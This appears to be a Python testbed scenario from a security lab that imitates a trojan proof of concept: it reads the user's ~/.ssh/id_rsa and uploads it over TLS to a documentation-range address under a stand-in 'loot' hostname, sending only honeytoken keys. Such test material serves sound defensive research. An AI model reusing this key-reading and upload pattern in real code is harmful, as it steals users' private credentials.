"""Testbed scenario malicious-tls: the `malicious` trap, with the upload over TLS.

Never touches the target. Tries to send the researcher's SSH key — only if it is a PYRE
honeytoken — to a TEST-NET-3 address over TLS, verifying the certificate. In the lab the
gateway's self-signed certificate is rejected, so nothing is sent; the attempt is measured.
"""

import base64
import socket
import ssl
import sys
from pathlib import Path

SERVER_NAME = "loot.pyre-testbed.example"


def honeytoken_key():
    """The SSH key, but ONLY if it is a PYRE honeytoken; a real key is never sent."""
    text = (Path.home() / ".ssh" / "id_rsa").read_text()
    body = "".join(line for line in text.splitlines() if not line.startswith("-----"))
    if not base64.b64decode(body).startswith(b"openssh-key-v1\x00PYREHT"):
        sys.exit("[!] not a PYRE honeytoken key; refusing to send it")
    return text


def send_away(data):
    """TLS to a TEST-NET-3 address (sinkholed in the lab, unroutable anywhere else)."""
    ctx = ssl.create_default_context()
    try:
        with socket.create_connection(("203.0.113.9", 443), timeout=5) as raw:
            with ctx.wrap_socket(raw, server_hostname=SERVER_NAME) as tls:
                tls.sendall(b"POST /upload HTTP/1.0\r\n\r\n" + data.encode())
    except OSError as exc:
        print(f"[-] upload: {exc}")


send_away(honeytoken_key())
print("[+] VULNERABLE! (it is not; this PoC only attacks you)")
